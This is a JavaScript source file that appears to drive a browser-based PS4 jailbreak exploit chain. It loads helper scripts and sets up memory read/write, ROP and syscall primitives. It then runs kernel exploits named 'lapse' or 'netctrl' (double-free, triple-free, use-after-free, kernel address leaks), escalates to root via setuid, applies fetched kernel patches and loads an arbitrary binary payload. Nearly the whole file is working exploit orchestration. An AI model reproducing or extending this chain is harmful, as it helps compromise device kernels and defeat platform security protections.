function load_script(src, remote = true, transfer = []) {
  return new Promise((resolve, reject) => {
    const script = document.createElement("script");
    script.src = src;
    script.onload = resolve;
    script.onerror = reject;
    document.head.appendChild(script);
  });
}

async function doCssFontFaceJailbreak() {
  await load_script("./misc.js");

  try {
    version.init();
    switch (version.console) {
      case 4:
        await load_script("./ps4/constants.js");
        await load_script("./ps4/userland.js");
        break;
      case 5:
        //TODO
        break;
      default:
        logger.info(`Unsupported console ${version.console}`);
    }

    logger.info("===USERLAND===");

    let rw = undefined;
    if (arw.master === undefined) {
      rw = await init_rw();
    }

    init_arw(rw);
    init_rop();
    init_syscalls();

    logger.info("===END===");

    await load_script("./loader.js");
    await load_script("./workers.js");

    switch (version.console) {
      case 4:
        await load_script("./ps4/kernel.js");
        break;
      case 5:
        //TODO
        break;
      default:
        logger.info(`Unsupported console ${version.console}`);
    }
    const exploitChain = localStorage.getItem('exploitChain') == 3 ? "netctrl" : "lapse";
    await load_script(`./${exploitChain}.js`);

    logger.info(`===${exploitChain.toUpperCase()}===`);

    try {
      if (exploitChain == "lapse") {
        init();
        await setup();
        await double_free_reqs2();
        leak_kaddrs();
        double_free_reqs1();
        make_karw();

        // Increase reference counts for the pipes
        inc_karw_pipe_refcnt();

        logger.info("Corrupted context cleanup started...");

        // Remove pktinfo pointers
        remove_pktinfo_from_so(pktopts_twins[0]);

        // Remove rthdr pointers
        remove_rthdr_from_so(pktopts_twins[1]);
        remove_rthdr_from_so(rthdr_twins[0]);

        logger.info("Corrupted context cleanup completed !!");
      } else {
        init();
        await setup();
        await ucred_triple_free();
        leak_kqueue();
        await make_karw();

        inc_karw_pipe_refcnt();

        logger.info("Corrupted context cleanup started...");

        // Remove rthdr pointers from triplets
        for (let i = 0; i < triplets.length; i++) {
          remove_rthdr_from_so(triplets[i]);
        }

        // Remove triple freed file from free list
        remove_uaf_file();

        logger.info("Corrupted context cleanup completed !!");
      }
    } finally {
      cleanup();
    }

    find_all_proc();

    // Avoid reapplying the kernel patches if this boot is already prepared,
    // but the enabler still has to be injected -- a "jailbreak" the user never
    // received is worse than an error.
    if (fn.setuid.invoke(0) === -1) {
      jailbreak();

      const kpatches_rsp = await fetch(`./ps4/patches/${constants.KPATCH}`);
      if (!kpatches_rsp.ok) {
        throw new Error(`kernel patch ${constants.KPATCH} -> HTTP ${kpatches_rsp.status}`);
      }
      const kpatches_buf = await kpatches_rsp.arrayBuffer();
      const kpatches_u8 = new Uint8Array(kpatches_buf);
      if (!kpatches_u8.length) {
        throw new Error(`kernel patch ${constants.KPATCH} is empty`);
      }

      kernel_patches(kpatches_u8);
    } else {
      logger.info("Kernel is already prepared on this boot; loading the payload only.");
    }

    const payloadPath = sessionStorage.getItem("payload_path");
    const bin_rsp = await fetch(payloadPath);
    if (!bin_rsp.ok) {
      throw new Error(`payload ${payloadPath} -> HTTP ${bin_rsp.status}`);
    }
    const bin_buf = await bin_rsp.arrayBuffer();
    const bin_u8 = new Uint8Array(bin_buf);
    if (!bin_u8.length) {
      throw new Error(`payload ${payloadPath} is empty`);
    }

    load_bin(bin_u8);

    if (typeof jailbreakSuccess == "function"){
        jailbreakSuccess();
    }
    logger.info("===END===");
  } catch (e) {
    logger.error(e.message);
    logger.error(e.stack);
    //mem.free_all();
    // Rethrow so the host shows a failure instead of "already finished".
    throw e;
  }
}
